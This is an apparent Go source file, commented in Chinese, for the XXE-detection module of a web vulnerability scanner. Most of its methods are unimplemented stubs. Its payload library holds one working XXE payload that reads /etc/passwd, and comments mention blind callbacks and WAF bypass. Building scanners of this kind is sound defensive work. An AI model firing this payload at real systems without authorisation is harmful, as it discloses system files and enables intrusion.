// Package vuln_web 实现 GOSM Web 漏洞扫描模块。
//
// xxe.go 实现 XXE 注入检测：外部实体注入、Blind XXE 回调检测。
package vuln_web

import (
	"context"
	"time"
)

// XXEPayloadType 表示 XXE Payload 的检测策略类型。
type XXEPayloadType int

const (
	// XXETypeClassic 表示经典外部实体注入（直接回显）。
	XXETypeClassic XXEPayloadType = iota
	// XXETypeBlind 表示 Blind XXE 回调检测（依赖外部 HTTP/DNS 接收）。
	XXETypeBlind
	// XXETypeParameter 表示参数实体注入（用于 Blind XXE 与 OOB）。
	XXETypeParameter
)

// XXEPayload 表示单个 XXE 测试 Payload。
type XXEPayload struct {
	// Type 检测策略类型。
	Type XXEPayloadType
	// XML 注入到目标请求体的 XML 内容。
	XML string
	// ExpectPattern 期望命中特征（如 "root:" 表示成功读取 /etc/passwd）。
	ExpectPattern string
	// CallbackURL Blind XXE 回调服务地址。
	CallbackURL string
}

// XXEDetector XXE 注入检测器，实现 Detector 接口。
type XXEDetector struct {
	// TargetURL 目标 URL（接受 XML 请求体）。
	TargetURL string
	// ContentType 请求 Content-Type（默认 application/xml）。
	ContentType string
	// Payloads XXE 测试 Payload 列表。
	Payloads []XXEPayload
	// CallbackServerAddr Blind XXE 回调服务地址（用于接收外带请求）。
	CallbackServerAddr string
	// Timeout 单次测试超时。
	Timeout time.Duration
	// WAFAdapter WAF 绕过适配器，nil 表示不应用绕过策略。
	WAFAdapter *WAFAdapter
	// Concurrency 并发 Payload 测试数。
	Concurrency int
	// ctx 用于取消与超时控制。
	ctx context.Context
}

// NewXXEDetector 创建 XXE 检测器实例。
func NewXXEDetector(targetURL string) *XXEDetector {
	// TODO: 初始化 XXEDetector，加载内置 Payload 库
	return &XXEDetector{
		TargetURL:   targetURL,
		ContentType: "application/xml",
		Payloads:    loadXXEPayloads(),
		Timeout:     10 * time.Second,
		Concurrency: 5,
		ctx:         context.Background(),
	}
}

// Name 返回检测器名称 "xxe"。
func (d *XXEDetector) Name() string { return "xxe" }

// Detect 执行 XXE 注入检测，返回发现的漏洞列表。
// 实现 vuln_web.Detector 接口。
func (d *XXEDetector) Detect(ctx context.Context) ([]WebVulnerability, error) {
	// TODO: 遍历 Payloads，对每个 Payload 调用 sendXXE
	// TODO: 按 Payload.Type 分派到对应验证方法
	_ = ctx
	return nil, nil
}

// detectClassic 执行经典 XXE 检测（直接回显外部实体内容）。
func (d *XXEDetector) detectClassic(payload XXEPayload) (*WebVulnerability, error) {
	// TODO: 发送读取 /etc/passwd 的 XML Payload
	// TODO: 检查响应中是否包含 ExpectPattern
	_ = payload
	return nil, nil
}

// detectBlind 执行 Blind XXE 检测（通过回调判断）。
func (d *XXEDetector) detectBlind(payload XXEPayload) (*WebVulnerability, error) {
	// TODO: 发送带外部 DTD 引用的 XML Payload
	// TODO: 查询 CallbackServerAddr 是否收到外带请求
	_ = payload
	return nil, nil
}

// detectParameterEntity 执行参数实体注入检测。
func (d *XXEDetector) detectParameterEntity(payload XXEPayload) (*WebVulnerability, error) {
	// TODO: 构造 %xxe; 参数实体引用绕过常规实体限制
	_ = payload
	return nil, nil
}

// sendXXE 发送单个 XXE Payload 并返回响应。
func (d *XXEDetector) sendXXE(payload XXEPayload) (string, error) {
	// TODO: 通过 WAFAdapter 应用绕过策略（若启用）
	// TODO: 使用 fasthttp 以 XML Content-Type 发送请求
	_ = payload
	return "", nil
}

// loadXXEPayloads 加载内置 XXE Payload 库。
func loadXXEPayloads() []XXEPayload {
	// TODO: 加载完整 Payload 列表
	return []XXEPayload{
		{Type: XXETypeClassic, XML: `<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>`, ExpectPattern: "root:"},
	}
}

// WithContext 注入 context 用于取消与超时控制。
func (d *XXEDetector) WithContext(ctx context.Context) *XXEDetector {
	// TODO: 替换内部 ctx 并返回 d
	if ctx == nil {
		return d
	}
	d.ctx = ctx
	return d
}

